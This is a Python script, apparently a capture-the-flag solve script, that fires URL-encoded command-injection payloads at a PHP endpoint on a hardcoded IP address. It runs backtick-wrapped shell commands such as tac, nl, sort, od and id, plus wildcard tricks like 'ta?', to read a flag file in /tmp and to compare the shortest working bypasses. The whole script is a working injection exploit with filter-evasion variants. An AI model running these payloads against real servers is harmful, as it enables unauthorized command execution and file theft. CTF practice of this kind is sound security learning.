import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, qs):
    url=T+"?"+qs
    try:
        b=urllib.request.urlopen(url, timeout=25).read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return
    marker=b"?>"
    idx=b.find(marker)
    pre=b[:idx] if idx>=0 else b
    after=b[idx+2:] if idx>=0 else b""
    # 正文里源码前缀之外的净输出
    net=b.replace(b'<?\r\n$filename = "/tmp/flag";\r\n$content = trim(file_get_contents($filename));\r\n?>',b'')
    print(f"[{label}] total={len(b)}B  full={b[:220]!r}")
    print(f"      PRE(?>之前)={pre[-120:]!r}  AFTER(?>之后)={after[:80]!r}")

print("=== 你的姿势（全量看正文）===")
run("echo `tac /tmp/f*`>", "cmd=echo%20%60tac%20/tmp/f*%60%3E")
run("`tac /tmp/f*`>",      "cmd=%60tac%20/tmp/f*%60%3E")
run("`id`>",               "cmd=%60id%60%3E")
print()
print("=== 更短的 === (对比: 谁更省事)")
run("`ta? /tmp/f*`>",      "cmd=%60ta%3F%20/tmp/f*%60%3E")   # ta? -> tac
run("`nl /tmp/f*`>",       "cmd=%60nl%20/tmp/f*%60%3E")
run("`sort /tmp/f*`>",     "cmd=%60sort%20/tmp/f*%60%3E")
run("`od -c /tmp/f*`>",    "cmd=%60od%20-c%20/tmp/f*%60%3E")
run("`* /tmp/f*`>",        "cmd=%60%%20/tmp/f*%60%3E".replace("%%","."))
